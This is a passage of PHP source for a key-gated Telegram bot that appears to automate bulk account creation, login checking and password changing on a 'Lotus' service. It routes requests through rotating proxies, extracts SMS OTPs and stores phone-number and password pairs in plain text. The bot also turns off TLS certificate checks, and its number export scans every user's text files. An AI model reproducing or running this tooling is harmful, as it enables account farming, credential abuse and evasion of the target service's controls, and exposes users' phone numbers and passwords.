        send_premium($chat_id, [['❌', null], [' PROXY FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    saveIncomingProxies($uid, $chat_id, $content, 'FILE');
}

/* ================= PERSISTENT CUSTOM PASSWORD ================= */

function getUserCustomPassword($uid) {
    $db = loadJson('custom_passwords.json', []);
    $val = $db[(string)$uid] ?? '';
    return is_string($val) && $val !== '' ? $val : LOTUS_PASSWORD;
}

function setUserCustomPassword($uid, $password) {
    $db = loadJson('custom_passwords.json', []);
    $pass = trim((string)$password);
    if ($pass === '' || in_array(strtolower($pass), ['default', 'reset', 'none'])) {
        unset($db[(string)$uid]);
        saveJson('custom_passwords.json', $db);
        return LOTUS_PASSWORD;
    }
    $db[(string)$uid] = $pass;
    saveJson('custom_passwords.json', $db);
    return $pass;
}

function tg($method, $params = []) {
    static $ch = null; if ($ch === null) $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => API_BASE . $method,
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($params),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 3,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

function ensureSideMenuCommands() {
    $flag_file = DATA_DIR . '/commands_set_lotus_v15.flag';
    if (file_exists($flag_file)) return;
    $commands = [
        ['command' => 'start', 'description' => '🚀 Start Bot'],
        ['command' => 'addproxy', 'description' => '🌐 Proxy Manager'],
        ['command' => 'login', 'description' => '🔐 Check Login'],
        ['command' => 'acc', 'description' => '💼 Account Manager (Create / Pass / Restore)'],
        ['command' => 'exportnums', 'description' => '📥 Export Unique Numbers'],
        ['command' => 'reset', 'description' => '🧹 Reset Temp Data'],
        ['command' => 'key', 'description' => '🔑 Key Manager'],
    ];
    $res = tg('setMyCommands', ['commands' => $commands]);
    if (!empty($res['ok'])) {
        tg('setChatMenuButton', ['menu_button' => ['type' => 'commands']]);
        @file_put_contents($flag_file, date('Y-m-d H:i:s'));
    }
}

function utf16_len($s) {
    if (function_exists('mb_convert_encoding')) return (int)(strlen(mb_convert_encoding($s, 'UTF-16LE', 'UTF-8')) / 2);
    return strlen($s);
}

function math_font($t) {
    static $m = null;
    if ($m === null) { $m = []; for ($i=0;$i<26;$i++){ $m[chr(65+$i)]=mb_chr(0x1D63C+$i,'UTF-8'); $m[chr(97+$i)]=mb_chr(0x1D656+$i,'UTF-8'); } }
    return strtr($t, $m);
}

function build_parts($parts, $bold = true, $uc = true, $bq = true) {
    $text = ''; $ents = []; $off = 0;
    foreach ($parts as $p) {
        $disp = (string)$p[0]; $etype = $p[2] ?? null;
        $isUrl = (bool)preg_match('#https?://#i', trim($disp));
        $isPhoneOnly = (bool)preg_match('#^[6-9]\d{9}$#', trim($disp));
        $skipStyle = $isUrl || $isPhoneOnly || $etype;
        if ($uc && !$skipStyle) $disp = mb_strtoupper($disp, 'UTF-8');
        if (!$skipStyle) $disp = math_font($disp);

        $len = utf16_len($disp);
        if ($etype) $ents[] = ['type'=>$etype,'offset'=>$off,'length'=>$len];
        elseif ($bold && $disp !== '') $ents[] = ['type'=>'bold','offset'=>$off,'length'=>$len];
        $text .= $disp; $off += $len;
    }
    if ($bq && $text !== '') $ents[] = ['type'=>'blockquote','offset'=>0,'length'=>utf16_len($text)];
    return [$text, $ents];
}

function send_premium($chat_id, $parts, $kb = null, $bq = true) {
    list($text, $ents) = build_parts($parts, true, true, $bq);
    $p = ['chat_id'=>$chat_id,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('sendMessage', $p);
}

function edit_premium($chat_id, $mid, $parts, $kb = null) {
    list($text, $ents) = build_parts($parts, true, true, true);
    $p = ['chat_id'=>$chat_id,'message_id'=>$mid,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('editMessageText', $p);
}

function sendDocument($chat_id, $filePath, $caption = '') {
    $ch = curl_init(API_BASE . 'sendDocument');
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'chat_id' => $chat_id,
            'document' => new CURLFile($filePath, 'text/plain', basename($filePath)),
            'caption' => $caption, 'parse_mode' => 'HTML'
        ],
        CURLOPT_TIMEOUT => 60, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

/* ================= KEY & DURATION SYSTEM ================= */

function parseDurationToSeconds($raw) {
    $s = strtolower(trim((string)$raw));
    if ($s === '' || in_array($s, ['unlimited', 'perm', 'permanent', 'life', 'lifetime', '0', 'inf'])) {
        return ['seconds' => null, 'label' => 'UNLIMITED'];
    }
    if (!preg_match('/^(\d+)\s*(m|min|mins|minute|minutes|h|hr|hrs|hour|hours|d|day|days|w|wk|wks|week|weeks)$/i', $s, $m)) {
        return null;
    }
    $val = (int)$m[1];
    if ($val <= 0) return null;
    $unit = strtolower($m[2][0]);
    if ($unit === 'm') return ['seconds' => $val * 60, 'label' => $val . ' MINUTE(S)'];
    if ($unit === 'h') return ['seconds' => $val * 3600, 'label' => $val . ' HOUR(S)'];
    if ($unit === 'd') return ['seconds' => $val * 86400, 'label' => $val . ' DAY(S)'];
    if ($unit === 'w') return ['seconds' => $val * 604800, 'label' => $val . ' WEEK(S)'];
    return null;
}

function formatRemainingTime($expiresAt) {
    if ($expiresAt === null) return 'UNLIMITED';
    $diff = (int)$expiresAt - time();
    if ($diff <= 0) return 'EXPIRED';
    $days = floor($diff / 86400);
    $hours = floor(($diff % 86400) / 3600);
    $mins = floor(($diff % 3600) / 60);
    $secs = $diff % 60;
    $parts = [];
    if ($days > 0) $parts[] = $days . 'd';
    if ($hours > 0) $parts[] = $hours . 'h';
    if ($mins > 0) $parts[] = $mins . 'm';
    if ($days === 0 && $hours === 0) $parts[] = $secs . 's';
    return implode(' ', $parts);
}

function getKeysDb() { return loadJson('keys.json', []); }
function saveKeysDb($db) { return saveJson('keys.json', $db); }

function createAccessKey($customKey, $durationRaw) {
    $parsed = parseDurationToSeconds($durationRaw);
    if ($parsed === null) return ['ok' => false, 'error' => 'INVALID DURATION (USE: 30m, 2h, 1d, 7d, 30d, OR UNLIMITED)'];

    $code = strtoupper(trim((string)$customKey));
    if ($code === '' || in_array($code, ['AUTO', 'RANDOM', 'GEN'])) {
        $code = 'L365-' . strtoupper(bin2hex(random_bytes(4)));
    } else {
        $code = preg_replace('/[^A-Z0-9_-]/', '', $code);
        if (strlen($code) < 3 || strlen($code) > 40) {
            return ['ok' => false, 'error' => 'KEY LENGTH MUST BE 3-40 CHARS (A-Z, 0-9, _, -)'];
        }
    }

    $db = getKeysDb();
    if (isset($db[$code])) {
        return ['ok' => false, 'error' => 'KEY ALREADY EXISTS: ' . $code];
    }

    $db[$code] = [
        'key' => $code,
        'duration_sec' => $parsed['seconds'],
        'duration_label' => $parsed['label'],
        'created_at' => time(),
        'activated_at' => null,
        'expires_at' => null,
        'assigned_to' => null,
        'active' => true,
    ];
    saveKeysDb($db);
    return ['ok' => true, 'entry' => $db[$code]];
}

function deleteAccessKey($code) {
    $code = strtoupper(trim((string)$code));
    $db = getKeysDb();
    if (!isset($db[$code])) return false;
    unset($db[$code]);
    saveKeysDb($db);
    return true;
}

function redeemAccessKey($uid, $code) {
    $code = strtoupper(trim((string)$code));
    $db = getKeysDb();
    if (!isset($db[$code])) {
        return ['ok' => false, 'msg' => 'INVALID KEY. CHECK AND TRY AGAIN.'];
    }
    $entry = $db[$code];
    if (empty($entry['active'])) {
        return ['ok' => false, 'msg' => 'THIS KEY IS INACTIVE / DELETED.'];
    }

    $now = time();
    if ($entry['expires_at'] !== null && $now >= (int)$entry['expires_at']) {
        unset($db[$code]);
        saveKeysDb($db);
        return ['ok' => false, 'msg' => 'THIS KEY HAS EXPIRED.'];
    }

    if ($entry['assigned_to'] !== null && (int)$entry['assigned_to'] !== (int)$uid) {
        return ['ok' => false, 'msg' => 'THIS KEY IS ALREADY USED BY ANOTHER USER.'];
    }

    if ($entry['activated_at'] === null) {
        $entry['activated_at'] = $now;
        $entry['assigned_to'] = (int)$uid;
        $entry['expires_at'] = ($entry['duration_sec'] !== null) ? ($now + (int)$entry['duration_sec']) : null;
        $db[$code] = $entry;
        saveKeysDb($db);
    }

    return ['ok' => true, 'entry' => $entry];
}

function getUserActiveKey($uid) {
    if (isAdmin($uid)) {
        return ['key' => 'ADMIN-ACCESS', 'duration_label' => 'UNLIMITED', 'expires_at' => null, 'remaining' => 'UNLIMITED'];
    }
    $db = getKeysDb();
    $now = time();
    $changed = false;
    $activeKey = null;

    foreach ($db as $code => $entry) {
        if ((int)($entry['assigned_to'] ?? 0) === (int)$uid) {
            if ($entry['expires_at'] !== null && $now >= (int)$entry['expires_at']) {
                unset($db[$code]);
                $changed = true;
            } elseif (!empty($entry['active'])) {
                $activeKey = $entry;
                $activeKey['remaining'] = formatRemainingTime($entry['expires_at']);
            }
        }
    }
    if ($changed) saveKeysDb($db);
    return $activeKey;
}

function hasValidKey($uid) {
    if (isAdmin($uid)) return true;
    return getUserActiveKey($uid) !== null;
}

/* ================= KEYBOARDS ================= */

function mainMenuKeyboard($uid = 0) {
    $rows = [
        [['text'=>math_font('AD NEW PROXY'),'style'=>'success'], ['text'=>math_font('AUTO MODE'),'style'=>'primary']],
        [['text'=>math_font('CHECK LOGIN'),'style'=>'success'], ['text'=>math_font('ACC'),'style'=>'primary']],
        [['text'=>math_font('EXPORT NUMBERS'),'style'=>'primary'], ['text'=>math_font('RESET'),'style'=>'danger']],
        [['text'=>math_font('KEY'),'style'=>'primary'], ['text'=>math_font('CANCEL'),'style'=>'danger']],
    ];
    return ['keyboard'=>$rows, 'resize_keyboard'=>true];
}

function cancelKeyboard() {
    return ['keyboard'=>[[['text'=>math_font('CANCEL'),'style'=>'danger']]],'resize_keyboard'=>true];
}

function forceJoinKeyboard($channels) {
    $rows = [];
    foreach ($channels as $i => $ch)
        $rows[] = [['text'=>math_font('JOIN CHANNEL'),'url'=>$ch['invite_url'],'style'=>($i%2===0?'danger':'primary')]];
    $rows[] = [['text'=>math_font('CHECK MEMBERSHIP'),'callback_data'=>'check_membership','style'=>'success']];
    return ['inline_keyboard'=>$rows];
}

function getSettings() { return loadJson('settings.json', ['channels'=>[],'maintenance'=>false]); }
function getUsers(){ return loadJson('users.json', []); }
function saveUsers($u){ return saveJson('users.json', $u); }
function getStates(){ return loadJson('states.json', []); }
function saveStates($s){ return saveJson('states.json', $s); }
function getVerified(){ return loadJson('verified.json', []); }
function saveVerified($v){ return saveJson('verified.json', $v); }
function getState($uid){ $s = getStates(); return $s[$uid] ?? null; }
function setState($uid, $s){ $a = getStates(); $a[$uid] = $s; saveStates($a); }
function clearState($uid){ $a = getStates(); unset($a[$uid]); saveStates($a); }

function setVerified($uid, $v = true){
    $a = getVerified();
    if ($v) $a[$uid] = time(); else unset($a[$uid]);
    saveVerified($a);
}

function ensureUser($uid, $name = '', $username = '') {
    $u = getUsers();
    if (!isset($u[$uid])) {
        $u[$uid] = ['id'=>$uid,'name'=>$name,'username'=>$username,'joined_at'=>date('Y-m-d H:i:s')];
        saveUsers($u);
    } else {
        $changed = false;
        if ($name !== '' && ($u[$uid]['name'] ?? '') !== $name) { $u[$uid]['name'] = $name; $changed = true; }
        if ($username !== '' && ($u[$uid]['username'] ?? '') !== $username) { $u[$uid]['username'] = $username; $changed = true; }
        if ($changed) saveUsers($u);
    }
}

function getUser($uid){ $u = getUsers(); return $u[$uid] ?? null; }
function accountsFile($uid) { return DATA_DIR . '/accounts_' . (int)$uid . '.txt'; }

function loadAccountsMap($uid) {
    $f = accountsFile($uid);
    $activePass = getUserCustomPassword($uid);
    $map = [];
    if (!file_exists($f)) return $map;

    $lines = @file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    if (!is_array($lines)) return $map;

    foreach ($lines as $rawLine) {
        $trim = trim((string)$rawLine);
        if ($trim === '') continue;
        $parts = explode('|', $trim);
        $ph = cleanPhone($parts[0] ?? '') ?? trim((string)($parts[0] ?? ''));
        if ($ph === '') continue;
        $ps = (isset($parts[1]) && trim((string)$parts[1]) !== '') ? trim((string)$parts[1]) : $activePass;
        unset($map[$ph]);
        $map[$ph] = $ps;
    }
    return $map;
}

function writeAccountsMap($uid, array $map) {
    $f = accountsFile($uid);
    $lines = [];
    foreach ($map as $ph => $ps) {
        $phClean = trim((string)$ph);
        $psClean = trim((string)$ps);
        if ($phClean === '' || $psClean === '') continue;
        $lines[] = $phClean . ' | ' . $psClean;
    }
    $content = empty($lines) ? '' : (implode("\n", $lines) . "\n");
    $fp = @fopen($f, 'c+');
    if (!$fp) return false;
    flock($fp, LOCK_EX);
    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, $content);
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return true;
}

function upsertAccount($uid, $phone, $password = null) {
    $cleanPh = cleanPhone($phone) ?? trim((string)$phone);
    if ($cleanPh === '') return false;
    $pass = ($password !== null && trim((string)$password) !== '') ? trim((string)$password) : getUserCustomPassword($uid);

    $f = accountsFile($uid);
    $fp = @fopen($f, 'c+');
    if (!$fp) return false;
    flock($fp, LOCK_EX);

    $raw = stream_get_contents($fp);
    $activePass = getUserCustomPassword($uid);
    $map = [];
    if ($raw !== false && trim($raw) !== '') {
        foreach (preg_split('/\r\n|\r|\n/', $raw) as $rawLine) {
            $trim = trim($rawLine);
            if ($trim === '') continue;
            $parts = explode('|', $trim);
            $ph = cleanPhone($parts[0] ?? '') ?? trim((string)($parts[0] ?? ''));
            if ($ph === '') continue;
            $ps = (isset($parts[1]) && trim((string)$parts[1]) !== '') ? trim((string)$parts[1]) : $activePass;
            unset($map[$ph]);
            $map[$ph] = $ps;
        }
    }

    unset($map[$cleanPh]);
    $map[$cleanPh] = $pass;

    $lines = [];
    foreach ($map as $ph => $ps) {
        $lines[] = $ph . ' | ' . $ps;
    }
    $out = implode("\n", $lines) . "\n";

    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, $out);
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return true;
}

function upsertAccountsBulk($uid, array $phonePassList) {
    if (empty($phonePassList)) return true;
    $cleanPh = cleanPhone($phonePassList[0]['phone'] ?? '');
    if (count($phonePassList) === 1 && $cleanPh) {
        return upsertAccount($uid, $cleanPh, $phonePassList[0]['password'] ?? null);
    }

    $f = accountsFile($uid);
    $fp = @fopen($f, 'c+');
    if (!$fp) return false;
    flock($fp, LOCK_EX);

    $raw = stream_get_contents($fp);
    $activePass = getUserCustomPassword($uid);
    $map = [];
    if ($raw !== false && trim($raw) !== '') {
        foreach (preg_split('/\r\n|\r|\n/', $raw) as $rawLine) {
            $trim = trim($rawLine);
            if ($trim === '') continue;
            $parts = explode('|', $trim);
            $ph = cleanPhone($parts[0] ?? '') ?? trim((string)($parts[0] ?? ''));
            if ($ph === '') continue;
            $ps = (isset($parts[1]) && trim((string)$parts[1]) !== '') ? trim((string)$parts[1]) : $activePass;
            unset($map[$ph]);
            $map[$ph] = $ps;
        }
    }

    foreach ($phonePassList as $item) {
        $ph = cleanPhone($item['phone'] ?? '') ?? trim((string)($item['phone'] ?? ''));
        if ($ph === '') continue;
        $ps = (isset($item['password']) && trim((string)$item['password']) !== '') ? trim((string)$item['password']) : $activePass;
        unset($map[$ph]);
        $map[$ph] = $ps;
    }

    $lines = [];
    foreach ($map as $ph => $ps) {
        $lines[] = $ph . ' | ' . $ps;
    }
    $out = empty($lines) ? '' : (implode("\n", $lines) . "\n");

    ftruncate($fp, 0);
    rewind($fp);
    fwrite($fp, $out);
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
    return true;
}

function saveAccount($uid, $phone, $userId, $password = null) {
    return upsertAccount($uid, $phone, $password);
}

function getAccountCount($uid) {
    return count(loadAccountsMap($uid));
}

function isPhoneRegistered($uid, $phone) {
    $clean = cleanPhone($phone) ?? trim((string)$phone);
    if ($clean === '') return false;
    $map = loadAccountsMap($uid);
    return isset($map[$clean]);
}

/* ================= RESTORE ACCOUNTS FROM TXT FILES ================= */

function extractAccountEntriesFromText($text, $fallbackPass) {
    $text = (string)$text;
    $entries = [];
    if ($text === '') return $entries;

    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $trim = trim($line);
        if ($trim === '') continue;

        if (strpos($trim, '|') !== false) {
            $parts = explode('|', $trim);
            $ph = cleanPhone($parts[0] ?? '');
            $ps = trim((string)($parts[1] ?? ''));
            if ($ph) {
                $entries[] = [
                    'phone' => $ph,
                    'password' => ($ps !== '' ? $ps : $fallbackPass),
                ];
                continue;
            }
        }

        foreach (extractPhonesFromText($trim) as $ph) {
            $entries[] = [
                'phone' => $ph,
                'password' => $fallbackPass,
            ];
        }
    }
    return $entries;
}

function extractPhonePassPairsFromText($text) {
    $text = (string)$text;
    $phones = [];
    $linePassByPhone = [];
    if ($text === '') return ['phones' => [], 'line_pass' => []];

    foreach (preg_split('/\r\n|\r|\n/', $text) as $rawLine) {
        $trim = trim($rawLine);
        if ($trim === '') continue;

        $matchedStructured = false;
        if (preg_match('/^\s*(?:\+91|91|0)?([6-9]\d{9})\s*(?:\||:|,|;|\t|\s+)\s*([^|\r\n]+?)(?:\s*\|.*)?$/u', $trim, $m)) {
            $ph = cleanPhone($m[1]);
            $ps = trim((string)$m[2]);
            if ($ph && $ps !== '' && cleanPhone($ps) === null) {
                if (!isset($phones[$ph])) $phones[$ph] = true;
                $linePassByPhone[$ph] = $ps;
                $matchedStructured = true;
            }
        }

        if (!$matchedStructured) {
            foreach (extractPhonesFromText($trim) as $ph) {
                if (!isset($phones[$ph])) $phones[$ph] = true;
            }
        }
    }

    return [
        'phones' => array_keys($phones),
        'line_pass' => $linePassByPhone,
    ];
}

function extractPhonePassPairsFromFile($fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) return null;
    return extractPhonePassPairsFromText($content);
}

function handleRestoreStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_restore_files', 'restored_count' => 0]);
    send_premium($chat_id, [
        ['♻️', null], [" RESTORE ACCOUNTS FROM TXT FILES\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["1. APNI PURANI .TXT FILES (SUCCESS / MY_ACCOUNTS / ANY .TXT) YAHAN FORWARD YA SEND KAREIN.\n", null],
        ["2. BOT UNME SE SAB NUMBERS + PASSWORDS READ KARKE DUPLICATES HATA KAR (LATEST PASSWORD KE SAATH) ACCOUNTS ME SAVE KAREGA.\n", null],
        ["3. SAB FILES BHEJNE KE BAAD 'DONE' LIKHEIN.", null],
    ], cancelKeyboard());
}

function handleRestoreFileInput($uid, $chat_id, $fileId, $fileName = '') {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) {
        send_premium($chat_id, [['❌', null], [' FILE READ NAHI HO PAYI. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }

    $activePass = getUserCustomPassword($uid);
    $entries = extractAccountEntriesFromText($content, $activePass);
    if (empty($entries)) {
        send_premium($chat_id, [['❌', null], [' IS FILE ME KOI VALID NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }

    upsertAccountsBulk($uid, $entries);
    $st = getState($uid) ?: ['step' => 'awaiting_restore_files', 'restored_count' => 0];
    $st['restored_count'] = (int)($st['restored_count'] ?? 0) + count($entries);
    setState($uid, $st);

    $totalSaved = getAccountCount($uid);
    $labelName = $fileName !== '' ? $fileName : 'file.txt';
    send_premium($chat_id, [
        ['✅', null], [" READ & MERGED: $labelName\n", null],
        ['💼', null], [" TOTAL UNIQUE ACCOUNTS: $totalSaved\n\n", null],
        ["AUR FILE BHEJEIN YA 'DONE' LIKHEIN.", null],
    ], cancelKeyboard());
}

function handleRestoreDone($uid, $chat_id) {
    $map = loadAccountsMap($uid);
    writeAccountsMap($uid, $map);
    clearState($uid);
    $totalUnique = count($map);
    send_premium($chat_id, [
        ['🎉', null], [" RESTORE COMPLETE!\n\n", null],
        ['💼', null], [" TOTAL UNIQUE ACCOUNTS SAVED: $totalUnique\n", null],
        ['🔑', null], [" LATEST PASSWORD KEPT FOR DUPLICATES\n", null],
        ['👇', null], [" 'MY ACCOUNTS' SE FILE DOWNLOAD KAREIN.", null],
    ], mainMenuKeyboard($uid));
}

/* ================= RESET & DEDUPLICATED NUMBER EXPORT ================= */

function resetBotTempDataKeepAccounts($uid) {
    $existingMap = loadAccountsMap($uid);
    if (!empty($existingMap)) {
        writeAccountsMap($uid, $existingMap);
    }

    clearState($uid);
    clearUserManualPage($uid);
    clearCpassCancelled($uid);

    foreach ([
        DATA_DIR . '/terminal_' . (int)$uid . '.json',
        DATA_DIR . '/userpage_' . (int)$uid . '.json',
        cpassCancelFile($uid),
    ] as $f) {
        if (file_exists($f)) @unlink($f);
    }

    foreach (glob(DATA_DIR . '/terminal_' . (int)$uid . '_*.json') ?: [] as $stFile) {
        @unlink($stFile);
    }

    $patterns = [
        DATA_DIR . '/success_' . (int)$uid . '_*.txt',
        DATA_DIR . '/loggedin_' . (int)$uid . '_*.txt',
        DATA_DIR . '/unlogin_' . (int)$uid . '_*.txt',
        DATA_DIR . '/pass_changed_' . (int)$uid . '_*.txt',
        DATA_DIR . '/pass_failed_' . (int)$uid . '_*.txt',
        DATA_DIR . '/my_accounts_fmt_' . (int)$uid . '_*.txt',
        DATA_DIR . '/all_numbers_' . (int)$uid . '_*.txt',
        DATA_DIR . '/proxy_login_log_' . (int)$uid . '_*.txt',
        DATA_DIR . '/working_proxies_' . (int)$uid . '_*.txt',
    ];
    foreach ($patterns as $pat) {
        foreach (glob($pat) ?: [] as $tmpFile) {
            @unlink($tmpFile);
        }
    }
    if (function_exists('gc_collect_cycles')) @gc_collect_cycles();
}

function collectUniqueNumbersFromExistingFiles($uid) {
    $unique = [];
    $filesScanned = 0;
    $seenFiles = [];

    $ownMap = loadAccountsMap($uid);
    foreach (array_keys($ownMap) as $ph) {
        $clean = cleanPhone($ph);
        if ($clean) $unique[$clean] = true;
    }

    $candidates = [];
    $userAcc = accountsFile($uid);
    if (file_exists($userAcc)) $candidates[] = $userAcc;

    foreach (glob(DATA_DIR . '/*.txt') ?: [] as $path) {
        $base = basename($path);
        if (preg_match('/^(success|loggedin|unlogin|pass_changed|pass_failed|my_accounts_fmt|all_numbers|proxies|proxy_login_log|working_proxies)_/i', $base)) {
            continue;
        }
        $candidates[] = $path;
    }

    foreach ($candidates as $path) {
        $real = @realpath($path) ?: $path;
        if (isset($seenFiles[$real]) || !is_file($real)) continue;
        $seenFiles[$real] = true;

        $content = @file_get_contents($real);
        if ($content === false || $content === '') continue;
        $filesScanned++;

        foreach (extractPhonesFromText($content) as $ph) {
            $unique[$ph] = true;
        }
    }

    return [
        'numbers' => array_keys($unique),
        'files_scanned' => $filesScanned,
    ];
}

function handleExportUniqueNumbers($uid, $chat_id) {
    $ownMap = loadAccountsMap($uid);
    if (!empty($ownMap)) {
        writeAccountsMap($uid, $ownMap);
    }

    $res = collectUniqueNumbersFromExistingFiles($uid);
    $numbers = $res['numbers'];
    $filesScanned = $res['files_scanned'];
    $totalUnique = count($numbers);

    if ($totalUnique === 0) {
        send_premium($chat_id, [
            ['❌', null], [" KOI NUMBER NAHI MILA.\n\n", null],
            ["PEHLE ACCOUNT BANAYEIN, 'RESTORE ACCOUNTS' SE PURANI FILE SAVE KAREIN YA NUMBER FILE BHEJEIN.", null],
        ], mainMenuKeyboard($uid));
        return;
    }

    $tmpFile = DATA_DIR . '/all_numbers_' . (int)$uid . '_' . time() . '.txt';
    file_put_contents($tmpFile, implode("\n", $numbers) . "\n");
    sendDocument(
        $chat_id,
        $tmpFile,
        "📥 <b>Unique Numbers Exported ($totalUnique)</b>\n📄 Files Read: <code>$filesScanned</code>\n✨ Duplicates Removed"
    );
    @unlink($tmpFile);
}

function handleResetCommand($uid, $chat_id) {
    resetBotTempDataKeepAccounts($uid);
    $accCount = getAccountCount($uid);
    $pxCount = count(loadSavedProxies());
    send_premium($chat_id, [
        ['🧹', null], [" TEMP DATA RESET COMPLETE!\n\n", null],
        ['💼', null], [" SAFE ACCOUNTS: $accCount\n", null],
        ['🌐', null], [" SAVED PROXIES: $pxCount\n", null],
        ['🛡️', null], [" ACCOUNTS, PROXIES & KEYS SURAKSHIT HAIN.", null],
    ], mainMenuKeyboard($uid));
}

function checkForceJoin($uid, $force = false) {
    if (isAdmin($uid)) return true;
    $v = getVerified(); $last = isset($v[$uid]) ? (is_numeric($v[$uid]) ? (int)$v[$uid] : 0) : 0;
    if (!$force && $last > 0 && (time() - $last) < JOIN_CACHE_TTL) return true;
    $channels = getSettings()['channels'] ?? [];
    if (empty($channels)) { setVerified($uid, true); return true; }

    $mh = curl_multi_init(); $hs = [];
    foreach ($channels as $i => $ch) {
        $c = curl_init(API_BASE . 'getChatMember');
        curl_setopt_array($c, [
            CURLOPT_RETURNTRANSFER=>true, CURLOPT_POST=>true,
            CURLOPT_POSTFIELDS=>json_encode(['chat_id'=>$ch['chat_id'],'user_id'=>$uid]),
            CURLOPT_HTTPHEADER=>['Content-Type: application/json'],
            CURLOPT_TIMEOUT=>4, CURLOPT_SSL_VERIFYPEER=>false,
        ]);
        curl_multi_add_handle($mh, $c); $hs[$i] = $c;
    }
    $active = null;
    do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.05); } while ($active && $mrc == CURLM_OK);
    $ok = true;
    foreach ($hs as $c) {
        $res = json_decode((string)curl_multi_getcontent($c), true);
        curl_multi_remove_handle($mh, $c); curl_close($c);
        $st = $res['result']['status'] ?? '';
        if (empty($res['ok']) || !in_array($st, ['member','administrator','creator'])) $ok = false;
    }
    curl_multi_close($mh); setVerified($uid, $ok); return $ok;
}

function sendJoinPrompt($chat_id) {
    $channels = getSettings()['channels'] ?? [];
    send_premium($chat_id, [
        ['❌', null], [" CHANNEL MEMBERSHIP REQUIRED!\n\n", null],
        ['📢', null], [" PEHLE CHANNEL JOIN KAREIN, PHIR CHECK PAR CLICK KAREIN.", null],
    ], forceJoinKeyboard($channels));
}

function sendKeyRequiredPrompt($chat_id, $uid) {
    send_premium($chat_id, [
        ['🔐', null], [" ACCESS KEY REQUIRED!\n\n", null],
        [" IS BOT KO USE KARNE KE LIYE VALID KEY CHAHIYE.\n", null],
        [" KEY DALNE KE LIYE 'KEY' BUTTON DABAYEIN YA /key BHEJEIN.", null],
    ], mainMenuKeyboard($uid));
}

function extractLotusOtp($body) {
    $body = trim((string)$body);
    if ($body === '') return null;
    if (preg_match('/Your OTP is\s*(\d{6})\b/i', $body, $m)) return $m[1];
    if (preg_match('/\bOTP\b[^0-9]{0,12}(\d{6})\b/i', $body, $m)) return $m[1];
    if (preg_match('/\b(\d{6})\b[^0-9a-zA-Z]{0,15}(?:is your OTP|OTP|code|verify|verification)/i', $body, $m)) return $m[1];
    if (preg_match('/(?:code|verify|verification)[^0-9]{0,12}(\d{6})\b/i', $body, $m)) return $m[1];
    if (preg_match('/(?<!\d)(\d{6})(?!\d)/', $body, $m)) return $m[1];
    return null;
}

function extractMsgBody($msg) {
    if (!is_array($msg)) return '';
    foreach (['body', 'message', 'text', 'msg', 'SMS', 'sms', 'content', 'otpBody', 'smsBody'] as $k) {
        if (isset($msg[$k]) && is_scalar($msg[$k]) && (string)$msg[$k] !== '') {
            return (string)$msg[$k];
        }
    }
    return '';
}

function extractMsgTimestamp($msg, $key = '') {
    if (is_array($msg)) {
        foreach (['timestamp', 'time', 'date', 'createdAt', 'created_at', 'ts', 'receivedAt', 'received_at'] as $f) {
            if (!isset($msg[$f]) || !is_scalar($msg[$f])) continue;
            $val = $msg[$f];
            if (is_numeric($val)) {
                $num = (float)$val;
                if ($num > 1e11) $num = $num / 1000.0;
                if ($num > 1577836800 && $num < 4102444800) return (int)floor($num);
            } else {
                $parsed = @strtotime((string)$val);
                if ($parsed !== false && $parsed > 1577836800) return (int)$parsed;
            }
        }
    }
    if ($key !== '' && is_numeric($key)) {
        $num = (float)$key;
        if ($num > 1e11) $num = $num / 1000.0;
        if ($num > 1577836800 && $num < 4102444800) return (int)floor($num);
    }
    return null;
}

function isOtpSentSuccess($code, $rawBody, $json) {
    if ($code < 200 || $code >= 300) return false;
    if (is_array($json)) {
        if (isset($json['success']) && $json['success'] === false) return false;
        if (isset($json['status']) && in_array(strtolower((string)$json['status']), ['false', 'fail', 'failed', 'error', '0'], true)) return false;

        if (!empty($json['success']) || (!empty($json['status']) && in_array(strtolower((string)$json['status']), ['success', 'ok', 'true', '1', 'sent'], true))) {
            return true;
        }
        $msg = strtolower((string)($json['message'] ?? $json['msg'] ?? $json['data']['message'] ?? ''));
        if ($msg !== '' && (strpos($msg, 'otp') !== false || strpos($msg, 'sent') !== false || strpos($msg, 'success') !== false)) {
            return true;
        }
    }
    $rawLow = strtolower(trim((string)$rawBody));
    if ($rawLow !== '' && (strpos($rawLow, 'otp') !== false || strpos($rawLow, 'sent') !== false) && strpos($rawLow, 'fail') === false && strpos($rawLow, 'error') === false) {
        return true;
    }
    return false;
}

function isRegisterSuccessResponse($code, $rawBody, $json) {
    if ($code < 200 || $code >= 300) return false;
    if (is_array($json)) {
        if (isset($json['success']) && $json['success'] === false) return false;
        if (isset($json['status']) && in_array(strtolower((string)$json['status']), ['false', 'fail', 'failed', 'error', '0'], true)) return false;

        $userId = $json['data']['userid'] ?? ($json['data']['user_id'] ?? ($json['userid'] ?? ($json['user_id'] ?? null)));
        if (!empty($userId)) return true;
